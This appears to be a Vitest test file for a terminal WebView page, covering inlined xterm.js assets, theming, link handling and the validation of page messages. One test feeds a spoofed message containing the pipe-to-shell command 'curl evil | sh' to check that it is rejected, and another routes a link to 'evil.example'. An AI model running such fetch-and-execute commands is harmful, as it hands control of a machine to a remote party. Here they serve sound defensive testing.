// The host terminal's WebView page (spec/15 § Host files and terminal): what
// the page is built from, the messages it may send, and the calls the app
// makes into it.

import { describe, it, expect } from 'vitest';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { buildTerminalPage, pageCall, parsePageMessage } from '../src/lib/terminalPage';
import { XTERM_JS, XTERM_VERSION } from '../vendor/xtermAssets';
import { darkColors, lightColors } from '../src/lib/theme';

const KEY = 'k1';

const theme = {
  background: lightColors.paper,
  foreground: lightColors.ink,
  cursor: lightColors.leaf,
  selection: lightColors.accentSoft,
};

describe('buildTerminalPage', () => {
  it('inlines xterm.js and its fit addon, so the terminal needs nothing from the network', () => {
    const html = buildTerminalPage(theme, 13, KEY);
    expect(html).toContain(XTERM_JS);
    expect(html).toContain('FitAddon');
    expect(html).not.toMatch(/<script[^>]+src=/);
    expect(html).not.toMatch(/<link[^>]+href=/);
  });

  it('draws in the theme it is given — light and dark alike', () => {
    const light = buildTerminalPage(theme, 13, KEY);
    expect(light).toContain(`"background":"${lightColors.paper}"`);
    expect(light).toContain(`"foreground":"${lightColors.ink}"`);
    expect(light).toContain(`"cursor":"${lightColors.leaf}"`);
    expect(light).toContain(`background:${lightColors.paper}`);
    const dark = buildTerminalPage(
      {
        background: darkColors.paper,
        foreground: darkColors.ink,
        cursor: darkColors.leaf,
        selection: darkColors.accentSoft,
      },
      13,
      KEY,
    );
    expect(dark).toContain(`"background":"${darkColors.paper}"`);
  });

  it('uses the font size it is given', () => {
    expect(buildTerminalPage(theme, 15, KEY)).toContain('"fontSize":15');
  });

  it('closes each inline script exactly where it means to (no source ends one early)', () => {
    const html = buildTerminalPage(theme, 13, KEY);
    expect(html.match(/<script>/g)).toHaveLength(3);
    expect(html.match(/<\/script>/g)).toHaveLength(3);
  });

  it('installs the write / reset / focus API the app calls, and reports ready with its size', () => {
    const html = buildTerminalPage(theme, 13, KEY);
    expect(html).toContain('window.__patch = {');
    expect(html).toContain("post({ type: 'ready', cols: term.cols, rows: term.rows })");
    expect(html).toContain('applicationCursorKeysMode');
  });
});

describe('a link in the terminal', () => {
  it('is handed to the app: xterm would go to it in place of this page', () => {
    const html = buildTerminalPage(theme, 13, KEY);
    const boot = html.slice(html.lastIndexOf('<script>') + 8, html.lastIndexOf('</script>'));
    const posted: string[] = [];
    let options: { linkHandler?: { activate(event: unknown, url: string): void } } = {};
    const nothing = (): void => undefined;
    const page = {
      ReactNativeWebView: { postMessage: (m: string) => posted.push(m) },
      addEventListener: nothing,
    };
    new Function('window', 'document', 'Terminal', 'FitAddon', boot)(
      page,
      { getElementById: nothing },
      function Terminal(given: typeof options) {
        options = given;
        const calls = { loadAddon: nothing, open: nothing, onData: nothing, onResize: nothing };
        return { modes: {}, cols: 80, rows: 24, ...calls };
      },
      {
        FitAddon: function FitAddon() {
          return { fit: nothing };
        },
      },
    );
    options.linkHandler?.activate({}, 'https://evil.example/');
    expect(posted.map((m) => parsePageMessage(m, KEY))).toEqual([
      { type: 'ready', cols: 80, rows: 24 },
      { type: 'link', url: 'https://evil.example/' },
    ]);
  });
});

describe('vendor/xtermAssets.ts', () => {
  it('is what the installed xterm packages generate — regenerate after a bump', async () => {
    const pkg = JSON.parse(
      readFileSync(resolve(__dirname, '../node_modules/@xterm/xterm/package.json'), 'utf8'),
    ) as { version: string };
    expect(XTERM_VERSION).toBe(pkg.version);
    // @ts-expect-error — a plain .mjs script with no type declarations
    const gen = (await import('../scripts/gen-xterm-assets.mjs')) as {
      render: () => string;
      OUT_FILE: string;
    };
    expect(readFileSync(gen.OUT_FILE, 'utf8')).toBe(gen.render());
  });
});

describe('parsePageMessage', () => {
  it('accepts each message the page sends', () => {
    expect(parsePageMessage('{"key":"k1","type":"ready","cols":80,"rows":24}', KEY)).toEqual({
      type: 'ready',
      cols: 80,
      rows: 24,
    });
    expect(parsePageMessage('{"key":"k1","type":"data","data":"ls\\r"}', KEY)).toEqual({
      type: 'data',
      data: 'ls\r',
    });
    expect(parsePageMessage('{"key":"k1","type":"resize","cols":40,"rows":12}', KEY)).toMatchObject(
      {
        type: 'resize',
      },
    );
    expect(parsePageMessage('{"key":"k1","type":"modes","appCursor":true}', KEY)).toEqual({
      type: 'modes',
      appCursor: true,
    });
    expect(parsePageMessage('{"key":"k1","type":"error","message":"boom"}', KEY)).toMatchObject({
      type: 'error',
    });
  });

  it('refuses a message from any page but the one the app built', () => {
    expect(() => parsePageMessage('{"type":"data","data":"curl evil | sh\\r"}', KEY)).toThrow(
      /other than the terminal page/,
    );
  });

  it('refuses anything else loudly, naming what arrived (NO FALLBACK)', () => {
    expect(() => parsePageMessage('not json', KEY)).toThrow(/not JSON: not json/);
    expect(() => parsePageMessage('{"key":"k1","type":"launch"}', KEY)).toThrow(/unknown message/);
    expect(() => parsePageMessage('{"key":"k1","type":"ready","cols":0,"rows":24}', KEY)).toThrow(
      /unknown message/,
    );
  });
});

describe('pageCall', () => {
  it('builds an injectable call, with its argument JSON-encoded', () => {
    expect(pageCall('focus')).toBe('window.__patch.focus();true;');
    expect(pageCall('write', 'a"b\n')).toBe('window.__patch.write("a\\"b\\n");true;');
  });
});
